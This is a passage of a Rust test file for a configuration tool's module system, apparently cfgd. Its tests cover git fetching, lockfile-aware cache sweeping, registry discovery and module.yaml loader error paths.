                let dest_page = std::fs::read_to_string(dest.join("index.md")).unwrap();
                assert_eq!(crate::normalize_line_endings(&dest_page), "# docs");
                let clone_page = std::fs::read_to_string(clone_dir.join("docs/index.md")).unwrap();
                assert_eq!(
                    crate::normalize_line_endings(&clone_page),
                    "# docs, version two, longer",
                    "a pinned fetch leaves the clone's own working tree where it was"
                );
            },
        );
    }

    /// The trees of `url`'s `v1.0` and `v2.0` under `cache`, and a lockfile
    /// in `config` naming `v2.0`.
    fn two_trees_and_a_lock_on_the_second(
        url: &str,
        cache: &Path,
        config: &Path,
    ) -> (std::path::PathBuf, std::path::PathBuf) {
        let (printer, _) = Printer::for_test();
        let mut trees = Vec::new();
        for tag in ["v1.0", "v2.0"] {
            let source = parse_git_source(&format!("{url}@{tag}")).unwrap();
            fetch_git_source(&source, cache, "docs", &printer).unwrap();
            trees.push(git_checkout_dir(cache, url, Some(tag)).unwrap());
        }
        let (v1, v2) = (trees[0].clone(), trees[1].clone());
        assert_ne!(v1, v2);
        crate::modules::save_lockfile(
            config,
            &crate::config::ModuleLockfile {
                modules: vec![ModuleLockEntry {
                    name: "docs".into(),
                    url: format!("{url}@v2.0"),
                    pinned_ref: "v2.0".into(),
                    commit: v2.file_name().unwrap().to_str().unwrap().to_string(),
                    integrity: String::new(),
                    subdir: None,
                }],
            },
        )
        .unwrap();
        (v1, v2)
    }

    /// Link `link` to `target` the way cfgd deploys a module file. On Windows
    /// the target is spelled with the `\\?\` prefix `canonicalize` returns
    /// there, so the sweep has to fold it to match the cache root.
    fn deploy_link(target: &Path, link: &Path) {
        #[cfg(windows)]
        let target = &std::path::PathBuf::from(format!(
            r"\\?\{}",
            std::fs::canonicalize(target)
                .unwrap()
                .display()
                .to_string()
                .trim_start_matches(r"\\?\")
        ));
        crate::create_symlink(target, link).unwrap();
    }

    fn record_deployed(state: &crate::state::StateStore, module: &str, link: &Path) {
        let apply = state
            .record_apply("p", "h", crate::state::ApplyStatus::Success, None)
            .unwrap();
        state
            .upsert_module_file(module, &crate::to_posix_fs_key(link), "", "Symlink", apply)
            .unwrap();
    }

    fn manifest_paths(state: &crate::state::StateStore) -> Vec<String> {
        state
            .module_file_manifest()
            .unwrap()
            .into_iter()
            .map(|row| format!("{}:{}", row.module_name, row.file_path))
            .collect()
    }

    #[test]
    #[serial_test::serial]
    fn a_sweep_keeps_every_tree_the_lockfile_or_the_state_store_reads() {
        crate::test_helpers::with_test_env_var(
            crate::CFGD_ALLOW_LOCAL_SOURCES_ENV,
            Some("1"),
            || {
                let src = tempfile::tempdir().unwrap();
                repo_with_two_doc_tags(src.path());
                let url = file_url(src.path());
                let cache = tempfile::tempdir().unwrap();
                let config = tempfile::tempdir().unwrap();
                let (v1, v2) =
                    two_trees_and_a_lock_on_the_second(&url, cache.path(), config.path());
                let state = crate::state::StateStore::open_in_memory().unwrap();
                let sweep = || {
                    crate::reconciler::sweep_unread_module_checkouts(
                        &crate::reconciler::ModuleCache {
                            state: &state,
                            config_dir: config.path(),
                            root: cache.path(),
                            modules: &[],
                            registries: &[],
                        },
                        std::time::Duration::ZERO,
                    )
                    .unwrap()
                };

                let recorded = serde_json::json!([{
                    "source": crate::to_posix_string(v1.join("docs").join("index.md")),
                    "target": "/elsewhere/index.md",
                }])
                .to_string();
                state
                    .upsert_module_state("other", None, "", "", Some(&recorded), "installed")
                    .unwrap();
                assert!(sweep().is_empty());
                assert!(
                    v1.join("docs").join("index.md").is_file(),
                    "a git file source the state store recorded keeps its tree"
                );

                state
                    .upsert_module_state("other", None, "", "", None, "installed")
                    .unwrap();
                let deployed = config.path().join("index-link.md");
                deploy_link(&v1.join("docs").join("index.md"), &deployed);
                record_deployed(&state, "other", &deployed);
                let failures = sweep();
                assert!(failures.is_empty(), "{failures:?}");
                assert!(
                    v1.join("docs").join("index.md").is_file(),
                    "a deployed link keeps the tree it points into"
                );
                state.delete_module_files("other").unwrap();

                state.remove_module_state("other").unwrap();
                assert!(sweep().is_empty());
                assert!(!v1.exists(), "a tree nothing reads is removed");
                assert!(
                    v2.join("docs").join("index.md").is_file(),
                    "the tree the lock entry reads stays"
                );
                assert!(
                    git_cache_dir(cache.path(), &url).join(".git").is_dir(),
                    "the clone a lock entry reads stays"
                );

                std::fs::remove_file(config.path().join("modules.lock")).unwrap();
                assert!(sweep().is_empty());
                assert!(
                    !git_cache_dir(cache.path(), &url).exists(),
                    "a clone nothing references any more is removed"
                );
            },
        );
    }

    /// A registry's clone is read by `cfgd module search` and `module add`
    /// and holds no lock entry, so the sweep keeps it for as long as
    /// `spec.modules.registries` names it and removes it once it does not.
    #[test]
    fn a_sweep_keeps_the_clone_of_every_configured_registry_and_removes_the_rest() {
        let cache = tempfile::tempdir().unwrap();
        let config = tempfile::tempdir().unwrap();
        let state = crate::state::StateStore::open_in_memory().unwrap();
        let configured = crate::config::ModuleRegistryEntry {
            name: "kept".into(),
            url: "https://example.invalid/kept.git".into(),
        };
        let dropped_url = "https://example.invalid/dropped.git";
        let clone_of = |url: &str| {
            let clone = git_cache_dir(cache.path(), url);
            std::fs::create_dir_all(clone.join(".git")).unwrap();
            std::fs::write(clone.join("module.yaml"), "x").unwrap();
            clone
        };
        let (kept, dropped) = (clone_of(&configured.url), clone_of(dropped_url));

        let failures = crate::reconciler::sweep_unread_module_checkouts(
            &crate::reconciler::ModuleCache {
                state: &state,
                config_dir: config.path(),
                root: cache.path(),
                modules: &[],
                registries: std::slice::from_ref(&configured),
            },
            std::time::Duration::ZERO,
        )
        .unwrap();
        assert!(failures.is_empty(), "{failures:?}");
        assert!(
            kept.join("module.yaml").is_file(),
            "the clone of a configured registry stays"
        );
        assert!(
            !dropped.exists(),
            "the clone of a registry no longer configured is removed"
        );
    }

    /// `cfgd module delete`, and `cfgd profile update --module -<name>` with
    /// the removal declined, leave the module's links in place and its file
    /// manifest rows with them. Each link keeps the tree it points into for as
    /// long as it exists and points there.
    #[test]
    #[serial_test::serial]
    fn a_link_left_behind_by_a_removed_module_keeps_its_tree_while_it_points_there() {
        crate::test_helpers::with_test_env_var(
            crate::CFGD_ALLOW_LOCAL_SOURCES_ENV,
            Some("1"),
            || {
                let src = tempfile::tempdir().unwrap();
                repo_with_two_doc_tags(src.path());
                let url = file_url(src.path());
                let cache = tempfile::tempdir().unwrap();
                let config = tempfile::tempdir().unwrap();
                let (v1, v2) =
                    two_trees_and_a_lock_on_the_second(&url, cache.path(), config.path());
                let state = crate::state::StateStore::open_in_memory().unwrap();
                let sweep = || {
                    crate::reconciler::sweep_unread_module_checkouts(
                        &crate::reconciler::ModuleCache {
                            state: &state,
                            config_dir: config.path(),
                            root: cache.path(),
                            modules: &[],
                            registries: &[],
                        },
                        std::time::Duration::ZERO,
                    )
                    .unwrap()
                };
                let left = config.path().join("left.md");
                deploy_link(&v1.join("docs").join("index.md"), &left);
                record_deployed(&state, "removed", &left);
                let gone = config.path().join("gone.md");
                record_deployed(&state, "removed", &gone);
                state
                    .upsert_module_state("applied", None, "", "", None, "installed")
                    .unwrap();
                let not_yet = config.path().join("not-yet.md");
                record_deployed(&state, "applied", &not_yet);

                let failures = sweep();
                assert!(failures.is_empty(), "{failures:?}");
                assert!(
                    v1.join("docs").join("index.md").is_file(),
                    "the link a removed module left keeps its tree"
                );
                assert_eq!(
                    manifest_paths(&state),
                    vec![
                        format!("applied:{}", crate::to_posix_fs_key(&not_yet)),
                        format!("removed:{}", crate::to_posix_fs_key(&left)),
                    ],
                    "the record of a link that is gone is dropped; an applied module's \
                     rows are its own manifest and stay"
                );

                std::fs::remove_file(&left).unwrap();
                let elsewhere = config.path().join("elsewhere.md");
                std::fs::write(&elsewhere, "mine").unwrap();
                crate::create_symlink(&elsewhere, &left).unwrap();
                let failures = sweep();
                assert!(failures.is_empty(), "{failures:?}");
                assert!(!v1.exists(), "a link pointing elsewhere keeps nothing");
                assert!(v2.is_dir());
                assert_eq!(
                    manifest_paths(&state),
                    vec![format!("applied:{}", crate::to_posix_fs_key(&not_yet))],
                    "the record of a link that points elsewhere is dropped"
                );
                assert_eq!(std::fs::read_to_string(&left).unwrap(), "mine");
            },
        );
    }

    #[test]
    fn fetch_git_source_errors_with_module_name_when_tag_is_unknown() {
        // Unknown tag → checkout_ref's revparse chain exhausts, giving
        // a GitFetchFailed surfaced with the module name in the message.
        // cfgd's CLI uses this error path to tell the user which module
        // failed.
        let src_dir = tempfile::tempdir().unwrap();
        let (_repo, _) = init_repo_with_commit(src_dir.path());

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let git_src = GitSource {
            repo_url: file_url(src_dir.path()),
            tag: Some("does-not-exist-v99".to_string()),
            git_ref: None,
            subdir: None,
        };

        let err = fetch_git_source(&git_src, cache.path(), "mymod", &printer).unwrap_err();
        let msg = err.to_string();
        assert!(
            msg.contains("does-not-exist-v99") || msg.contains("cannot find ref"),
            "error must reference the missing tag or ref-resolution failure: {msg}"
        );
    }

    #[test]
    #[serial_test::serial]
    fn fetch_git_source_errors_when_repo_url_is_unreachable_path() {
        // Clone from a file:// URL pointing at a path that doesn't exist.
        // Both the git CLI and the libgit2 fallback must fail, so cfgd
        // surfaces GitFetchFailed referencing the module.
        let bogus_src = tempfile::tempdir().unwrap();
        let bogus_path = bogus_src.path().join("nonexistent-repo");
        // Do NOT create this path — repo doesn't exist.

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let git_src = GitSource {
            repo_url: crate::test_helpers::file_url(&bogus_path),
            tag: None,
            git_ref: None,
            subdir: None,
        };

        let err = fetch_git_source(&git_src, cache.path(), "mymod", &printer).unwrap_err();
        let msg = err.to_string();
        assert!(
            msg.contains("mymod") || msg.contains("nonexistent-repo") || msg.contains("clone"),
            "error must mention module/url/clone-failure: {msg}"
        );
        assert_names_both_reasons(&msg, "class=");
    }

    /// `msg` holds libgit2's reason, marked by `libgit2`, then the git CLI's.
    fn assert_names_both_reasons(msg: &str, libgit2: &str) {
        let (first, git_cli) = msg
            .split_once("; git CLI exit code 128: ")
            .unwrap_or_else(|| panic!("no git CLI reason: {msg}"));
        assert!(first.contains(libgit2), "{msg}");
        assert!(!git_cli.trim().is_empty(), "{msg}");
    }

    #[test]
    fn a_registry_whose_tags_cannot_be_listed_names_gits_reason() {
        let tmp = tempfile::tempdir().unwrap();
        let gone = file_url(&tmp.path().join("gone.git"));
        let failed = super::registry::latest_module_version_remote(&gone, "tmux")
            .unwrap_err()
            .to_string();
        assert!(
            failed.contains("ls-remote --tags failed; git CLI exit code 128: "),
            "{failed}"
        );
    }

    #[test]
    #[serial_test::serial]
    fn a_module_fetch_that_fails_twice_names_both_reasons() {
        let tmp = tempfile::tempdir().unwrap();
        let gone = file_url(&tmp.path().join("gone.git"));
        let unopenable = tmp.path().join("unopenable");
        std::fs::create_dir(&unopenable).unwrap();
        let no_origin = tmp.path().join("no-origin");
        git2::Repository::init(&no_origin).unwrap();
        let dead_origin = tmp.path().join("dead-origin");
        git2::Repository::init(&dead_origin)
            .unwrap()
            .remote("origin", &gone)
            .unwrap();
        let git_src = GitSource {
            repo_url: gone,
            tag: None,
            git_ref: None,
            subdir: None,
        };

        for (checkout, stage) in [
            (unopenable, "cannot open repo: "),
            (no_origin, "no 'origin' remote: "),
            (dead_origin, "fetch failed: "),
        ] {
            let (printer, _) = Printer::for_test();
            let msg = fetch_existing_repo(&checkout, &git_src, "mymod", &printer)
                .unwrap_err()
                .to_string();
            assert_names_both_reasons(&msg, stage);
        }
    }

    #[test]
    fn fetch_git_source_checks_out_branch_via_git_ref() {
        // The `ref` field (from `?ref=branchname`) takes the branch lookup
        // path in checkout_ref — first as `refs/remotes/origin/<ref>`. This test
        // creates a `topic` branch on source, points it at the first commit,
        // then adds a new commit to master so default-branch HEAD differs.
        let src_dir = tempfile::tempdir().unwrap();
        let (src_repo, first_commit) = init_repo_with_commit(src_dir.path());
        let _tip = add_commit(&src_repo, "advance.txt", "advance");
        // Create branch `topic` pinned to first_commit.
        let first_commit_obj = src_repo.find_commit(first_commit).unwrap();
        src_repo.branch("topic", &first_commit_obj, false).unwrap();

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let git_src = GitSource {
            repo_url: file_url(src_dir.path()),
            tag: None,
            git_ref: Some("topic".to_string()),
            subdir: None,
        };

        let dest = fetch_git_source(&git_src, cache.path(), "mymod", &printer).unwrap();
        assert_eq!(
            checked_out_commit(cache.path(), &git_src).unwrap(),
            first_commit.to_string(),
            "git_ref=topic should check out the topic-branch tip (first commit)"
        );
        assert!(
            !dest.join("advance.txt").exists(),
            "the topic checkout must not hold a file committed only on master"
        );
    }

    #[test]
    fn fetch_git_source_cache_path_is_deterministic_for_same_url() {
        // git_cache_dir derives the cache subdir from sha256(repo_url). The
        // same URL must always resolve to the same cache subdir — cfgd's
        // GitOps drift detector relies on this stability.
        let src_dir = tempfile::tempdir().unwrap();
        let (_repo, _) = init_repo_with_commit(src_dir.path());

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let git_src = GitSource {
            repo_url: file_url(src_dir.path()),
            tag: None,
            git_ref: None,
            subdir: None,
        };

        let dest1 = fetch_git_source(&git_src, cache.path(), "mymod", &printer).unwrap();
        let dest2 = fetch_git_source(&git_src, cache.path(), "mymod", &printer).unwrap();
        assert_eq!(dest1, dest2);
        // And the cache directory is a child of `cache.path()`, not
        // outside it (sanity check for the hash-prefix layout).
        assert!(dest1.starts_with(cache.path()));
    }

    // -------------------------------------------------------------------
    // fetch_registry_modules + latest_module_version — drive against a
    // local file:// fixture containing modules/<name>/module.yaml and a
    // tag matching the `<name>/v<X.Y.Z>` convention.
    // -------------------------------------------------------------------

    /// Build a source repo at `src_dir` that contains `modules/<mod>/module.yaml`
    /// and tag the HEAD commit as `<mod>/v<version>`. Returns the working
    /// (non-bare) repo path — the file:// URL of this path serves the
    /// registry to `fetch_registry_modules`.
    fn make_registry_source_with_module(
        src_dir: &Path,
        mod_name: &str,
        version: &str,
        description: &str,
    ) -> git2::Oid {
        let src_repo = git2::Repository::init(src_dir).unwrap();
        let module_rel = format!("modules/{mod_name}/module.yaml");
        let module_yaml = format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {mod_name}\n  description: {description}\nspec: {{}}\n"
        );
        std::fs::create_dir_all(src_dir.join("modules").join(mod_name)).unwrap();
        std::fs::write(src_dir.join(&module_rel), &module_yaml).unwrap();
        let mut index = src_repo.index().unwrap();
        index.add_path(std::path::Path::new(&module_rel)).unwrap();
        index.write().unwrap();
        let tree_id = index.write_tree().unwrap();
        let tree = src_repo.find_tree(tree_id).unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        let commit_id = src_repo
            .commit(Some("HEAD"), &sig, &sig, "add module", &tree, &[])
            .unwrap();
        let commit = src_repo.find_commit(commit_id).unwrap();
        src_repo
            .tag_lightweight(&format!("{mod_name}/v{version}"), commit.as_object(), false)
            .unwrap();
        drop(tree);
        commit_id
    }

    #[test]
    fn fetch_registry_modules_discovers_module_yaml_under_modules_dir() {
        use crate::config::ModuleRegistryEntry;
        use crate::modules::registry::fetch_registry_modules;

        let src_dir = tempfile::tempdir().unwrap();
        make_registry_source_with_module(src_dir.path(), "foo", "1.0.0", "Foo module");

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let registry = ModuleRegistryEntry {
            name: "test-registry".to_string(),
            url: file_url(src_dir.path()),
        };

        let modules = fetch_registry_modules(&registry, cache.path(), &printer).unwrap();
        assert_eq!(modules.len(), 1, "expected one discovered module");
        let m = &modules[0];
        assert_eq!(m.name, "foo");
        assert_eq!(m.description, "Foo module");
        assert_eq!(m.registry, "test-registry");
        // group_module_tags keeps everything after the first slash verbatim
        // — the `v` prefix is part of the registry's `<mod>/v<X.Y.Z>` tag
        // convention and surfaces in the published tag list.
        assert_eq!(m.tags, vec!["v1.0.0".to_string()]);
    }

    #[test]
    fn fetch_registry_modules_errors_when_repo_has_no_modules_dir() {
        // No `modules/` directory in the source repo → SourceFetchFailed.
        use crate::config::ModuleRegistryEntry;
        use crate::modules::registry::fetch_registry_modules;

        let src_dir = tempfile::tempdir().unwrap();
        // Only README.md, no modules/.
        let (_repo, _commit) = init_repo_with_commit(src_dir.path());

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let registry = ModuleRegistryEntry {
            name: "no-modules".to_string(),
            url: file_url(src_dir.path()),
        };

        let err = fetch_registry_modules(&registry, cache.path(), &printer)
            .expect_err("registry without modules/ dir should fail");
        let msg = err.to_string();
        assert!(
            msg.contains("modules/") || msg.contains("no modules"),
            "error should reference missing modules/ dir, got: {msg}"
        );
    }

    #[test]
    fn fetch_registry_modules_returns_multiple_modules_sorted_by_name() {
        use crate::config::ModuleRegistryEntry;
        use crate::modules::registry::fetch_registry_modules;

        let src_dir = tempfile::tempdir().unwrap();
        // Seed two modules in one source repo by initialising then committing twice.
        make_registry_source_with_module(src_dir.path(), "zeta", "0.1.0", "Zeta");
        // Append a second module + tag via the existing repo on disk.
        let src_repo = git2::Repository::open(src_dir.path()).unwrap();
        let module_rel = "modules/alpha/module.yaml";
        std::fs::create_dir_all(src_dir.path().join("modules/alpha")).unwrap();
        std::fs::write(
            src_dir.path().join(module_rel),
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: alpha\n  description: A\nspec: {}\n",
        )
        .unwrap();
        let mut index = src_repo.index().unwrap();
        index.add_path(std::path::Path::new(module_rel)).unwrap();
        index.write().unwrap();
        let tree_id = index.write_tree().unwrap();
        let tree = src_repo.find_tree(tree_id).unwrap();
        let parent = src_repo.head().unwrap().peel_to_commit().unwrap();
        let sig = git2::Signature::now("t", "t@example.com").unwrap();
        let commit_id = src_repo
            .commit(Some("HEAD"), &sig, &sig, "add alpha", &tree, &[&parent])
            .unwrap();
        let commit = src_repo.find_commit(commit_id).unwrap();
        src_repo
            .tag_lightweight("alpha/v2.0.0", commit.as_object(), false)
            .unwrap();
        drop(tree);

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let registry = ModuleRegistryEntry {
            name: "multi-reg".to_string(),
            url: file_url(src_dir.path()),
        };

        let modules = fetch_registry_modules(&registry, cache.path(), &printer).unwrap();
        let names: Vec<&str> = modules.iter().map(|m| m.name.as_str()).collect();
        assert_eq!(
            names,
            vec!["alpha", "zeta"],
            "modules must be sorted alphabetically"
        );
    }

    #[test]
    fn latest_module_version_returns_highest_semver_tag() {
        // Seed a registry repo, prime its cache via fetch_registry_modules,
        // then ask latest_module_version for "foo". The single tag is 1.0.0
        // and should come back unchanged.
        use crate::config::ModuleRegistryEntry;
        use crate::modules::registry::{fetch_registry_modules, latest_module_version};

        let src_dir = tempfile::tempdir().unwrap();
        make_registry_source_with_module(src_dir.path(), "foo", "1.0.0", "Foo");

        let cache = tempfile::tempdir().unwrap();
        let (printer, _) = Printer::for_test();
        let registry = ModuleRegistryEntry {
            name: "for-latest".to_string(),
            url: file_url(src_dir.path()),
        };

        let _ = fetch_registry_modules(&registry, cache.path(), &printer).unwrap();
        let latest = latest_module_version(&registry, "foo", cache.path()).unwrap();
        assert_eq!(latest.as_deref(), Some("v1.0.0"));

        // Unknown module → None (no key in the tags map).
        let unknown = latest_module_version(&registry, "ghost", cache.path()).unwrap();
        assert!(unknown.is_none());
    }
}

// ---------------------------------------------------------------------------
// loader.rs — coverage for uncovered branches
// ---------------------------------------------------------------------------

/// Create a valid module.yaml at `mod_dir/module.yaml` for a module named `name`.
fn write_valid_module_yaml(mod_dir: &Path, name: &str) {
    std::fs::create_dir_all(mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {name}\nspec: {{}}\n"
        ),
    )
    .unwrap();
}

/// `read_module_yaml_capped` must reject a file that exceeds MAX_MODULE_SIZE (10 MB).
/// The error must contain "too large".
#[test]
fn load_module_oversized_file_rejected() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("huge");
    std::fs::create_dir_all(&mod_dir).unwrap();

    // Write a file of exactly 10 MB + 1 byte so meta.len() > MAX_MODULE_SIZE.
    let oversized: Vec<u8> = vec![b'#'; 10 * 1024 * 1024 + 1];
    std::fs::write(mod_dir.join("module.yaml"), &oversized).unwrap();

    let result = load_module(&mod_dir);
    assert!(result.is_err(), "oversized module.yaml must be rejected");
    let msg = result.unwrap_err().to_string();
    assert!(
        msg.contains("too large"),
        "error must mention 'too large': {msg}"
    );
}

/// `load_modules` with an oversized module.yaml inside the modules/ dir
/// must propagate the same error through the scanning loop.
#[test]
fn load_modules_oversized_file_in_modules_dir_rejected() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("bloat");
    std::fs::create_dir_all(&mod_dir).unwrap();

    let oversized: Vec<u8> = vec![b'#'; 10 * 1024 * 1024 + 1];
    std::fs::write(mod_dir.join("module.yaml"), &oversized).unwrap();

    let result = load_modules(dir.path());
    assert!(
        result.is_err(),
        "oversized module.yaml must fail load_modules"
    );
    let msg = result.unwrap_err().to_string();
    assert!(
        msg.contains("too large"),
        "error must mention 'too large': {msg}"
    );
}

/// `load_modules` must error with a message containing "cannot read modules directory"
/// when the `modules/` directory itself is not readable (Unix only; skip as root).
#[test]
#[cfg(unix)]
fn load_modules_unreadable_directory_errors_as_non_root() {
    use std::os::unix::fs::PermissionsExt;

    // Running as root bypasses permission checks — skip to avoid false pass.
    if crate::is_root() {
        return;
    }

    let dir = tempfile::tempdir().unwrap();
    let modules_dir = dir.path().join("modules");
    std::fs::create_dir_all(&modules_dir).unwrap();

    // Write one valid module so the dir isn't empty.
    write_valid_module_yaml(&modules_dir.join("mod1"), "mod1");

    // Remove read + execute permission from modules/ so read_dir fails.
    std::fs::set_permissions(&modules_dir, std::fs::Permissions::from_mode(0o000)).unwrap();

    let result = load_modules(dir.path());

    // Restore permissions before any assertion so tempdir cleanup doesn't panic.
    std::fs::set_permissions(&modules_dir, std::fs::Permissions::from_mode(0o755)).unwrap();

    assert!(result.is_err(), "unreadable modules dir must error");
    let msg = result.unwrap_err().to_string();
    assert!(
        msg.contains("cannot read modules directory"),
        "error must name the directory problem: {msg}"
    );
}

/// `read_module_yaml_capped` error path (lines 37-41): file exists (so metadata
/// succeeds) but cannot be read because permissions are removed (Unix only, non-root).
#[test]
#[cfg(unix)]
fn load_module_unreadable_yaml_errors_as_non_root() {
    use std::os::unix::fs::PermissionsExt;

    if crate::is_root() {
        return; // root reads a 0o000 module.yaml; the read failure cannot be staged
    }

    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("secret");
    write_valid_module_yaml(&mod_dir, "secret");

    // Remove read permission from module.yaml so fs::read_to_string fails.
    let yaml = mod_dir.join("module.yaml");
    std::fs::set_permissions(&yaml, std::fs::Permissions::from_mode(0o000)).unwrap();

    let result = load_module(&mod_dir);

    // Restore before asserting so tempdir cleanup succeeds.
    std::fs::set_permissions(&yaml, std::fs::Permissions::from_mode(0o644)).unwrap();

    assert!(result.is_err(), "unreadable module.yaml must error");
    let msg = result.unwrap_err().to_string();
    assert!(
        msg.contains("cannot read module file"),
        "error must say 'cannot read module file': {msg}"
    );
}

/// `load_module` when the directory has no `module.yaml` must return
/// `ModuleError::NotFound` with the directory base-name in the message.
#[test]
fn load_module_missing_yaml_returns_not_found() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("mymod");
    std::fs::create_dir_all(&mod_dir).unwrap();

    let result = load_module(&mod_dir);
    assert!(result.is_err());
    let msg = result.unwrap_err().to_string();
    assert!(
        msg.contains("not found") || msg.contains("mymod"),
        "expected NotFound mentioning 'mymod': {msg}"
    );
}

/// `load_module` with a malformed YAML file must return a parse error, not panic.
#[test]
fn load_module_malformed_yaml_errors() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("badmod");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        "this: is: not: valid: yaml: {{{",
    )
    .unwrap();

    let result = load_module(&mod_dir);
    assert!(result.is_err(), "malformed YAML must fail");
    // The error must be a real parse error, not a NotFound.
    let msg = result.unwrap_err().to_string();
    assert!(
        !msg.contains("not found"),
        "malformed YAML error must not say 'not found': {msg}"
    );
}

/// `load_module` with a YAML file whose `kind` is wrong must propagate the
/// parse error (kind mismatch), not silently succeed.
#[test]
fn load_module_wrong_kind_errors() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("wrongkind");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: wrongkind\nspec: {}\n",
    )
    .unwrap();

    let result = load_module(&mod_dir);
    assert!(result.is_err(), "wrong kind must fail");
}

/// `load_module` must populate `name`, `spec`, and `dir` from a valid file.
#[test]
fn load_module_populates_all_fields() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("fullmod");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: fullmod\nspec:\n  depends: [base]\n  packages:\n    - name: ripgrep\n",
    )
    .unwrap();

    let module = load_module(&mod_dir).unwrap();
    assert_eq!(module.name, "fullmod");
    assert_eq!(module.spec.depends, vec!["base"]);
    assert_eq!(module.spec.packages.len(), 1);
    assert_eq!(module.spec.packages[0].name, "ripgrep");
    assert_eq!(module.dir, mod_dir);
    assert!(module.origin.is_none());
}

// ---------------------------------------------------------------------------
// loader.rs — load_modules skip logic
// ---------------------------------------------------------------------------

/// `load_modules` must silently skip non-directory entries inside `modules/`.
/// Only actual subdirectories with `module.yaml` should be loaded.
#[test]
fn load_modules_skips_plain_files_in_modules_dir() {
    let dir = tempfile::tempdir().unwrap();
    let modules_dir = dir.path().join("modules");
    std::fs::create_dir_all(&modules_dir).unwrap();

    // A plain file (not a directory) — must be ignored.
    std::fs::write(modules_dir.join("not-a-module.yaml"), "ignored").unwrap();

    // A valid module directory alongside it.
    write_valid_module_yaml(&modules_dir.join("realmod"), "realmod");

    let result = load_modules(dir.path()).unwrap();
    assert_eq!(
        result.len(),
        1,
        "only the directory module should be loaded"
    );
    assert!(result.contains_key("realmod"));
}

/// `load_modules` must silently skip subdirectories that have no `module.yaml`.
#[test]
fn load_modules_skips_dirs_without_module_yaml() {
    let dir = tempfile::tempdir().unwrap();
    let modules_dir = dir.path().join("modules");
    std::fs::create_dir_all(&modules_dir).unwrap();

    // A subdirectory without module.yaml.
    std::fs::create_dir_all(modules_dir.join("empty-subdir")).unwrap();

    // A valid module alongside it.
    write_valid_module_yaml(&modules_dir.join("good"), "good");

    let result = load_modules(dir.path()).unwrap();
    assert_eq!(result.len(), 1);
    assert!(result.contains_key("good"));
}

// ---------------------------------------------------------------------------
// registry.rs — coverage for uncovered branches
// ---------------------------------------------------------------------------

/// `fetch_registry_modules` must use the fetch-existing path (lines ~180) when
/// the cache directory is already populated from a previous clone.
#[test]
fn fetch_registry_modules_fetch_existing_path_on_second_call() {
    use crate::config::ModuleRegistryEntry;
    use crate::modules::registry::fetch_registry_modules;
    use crate::output::Printer;
    use crate::test_helpers::file_url;

    let src_dir = tempfile::tempdir().unwrap();

    // Initialise a git repo with one module.
    let src_repo = git2::Repository::init(src_dir.path()).unwrap();
    let module_rel = "modules/mytool/module.yaml";
    std::fs::create_dir_all(src_dir.path().join("modules/mytool")).unwrap();
    std::fs::write(
        src_dir.path().join(module_rel),
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: mytool\nspec: {}\n",
    )
    .unwrap();
    let mut index = src_repo.index().unwrap();
    index.add_path(std::path::Path::new(module_rel)).unwrap();
    index.write().unwrap();
    let tree_id = index.write_tree().unwrap();
    let tree = src_repo.find_tree(tree_id).unwrap();
    let sig = git2::Signature::now("t", "t@test.com").unwrap();
    let commit_id = src_repo
        .commit(Some("HEAD"), &sig, &sig, "init", &tree, &[])
        .unwrap();
    let commit = src_repo.find_commit(commit_id).unwrap();
    src_repo
        .tag_lightweight("mytool/v1.0.0", commit.as_object(), false)
        .unwrap();
    drop(tree);

    let cache = tempfile::tempdir().unwrap();
    let (printer, _) = Printer::for_test();
    let registry = ModuleRegistryEntry {
        name: "second-call".to_string(),
        url: file_url(src_dir.path()),
    };

    // First call: clone path (else branch).
    let first = fetch_registry_modules(&registry, cache.path(), &printer).unwrap();
    assert_eq!(first.len(), 1);
    assert_eq!(first[0].name, "mytool");

    // Second call: the cache dir now contains a `.git` entry, so the
    // `if cache_dir.join(".git").exists()` branch runs (line ~180).
    let second = fetch_registry_modules(&registry, cache.path(), &printer).unwrap();
    assert_eq!(second.len(), 1);
    assert_eq!(second[0].name, "mytool");
    assert_eq!(second[0].tags, vec!["v1.0.0"]);
}

/// `fetch_registry_modules` must silently skip non-directory entries under
/// `modules/` in the registry repo (line ~204).
#[test]
fn fetch_registry_modules_skips_non_dir_entries() {
    use crate::config::ModuleRegistryEntry;
    use crate::modules::registry::fetch_registry_modules;
    use crate::output::Printer;
    use crate::test_helpers::file_url;

    let src_dir = tempfile::tempdir().unwrap();
    let src_repo = git2::Repository::init(src_dir.path()).unwrap();

    // `modules/` dir with a plain file and a valid module subdir.
    std::fs::create_dir_all(src_dir.path().join("modules/real")).unwrap();
    let module_rel = "modules/real/module.yaml";
    std::fs::write(
        src_dir.path().join(module_rel),
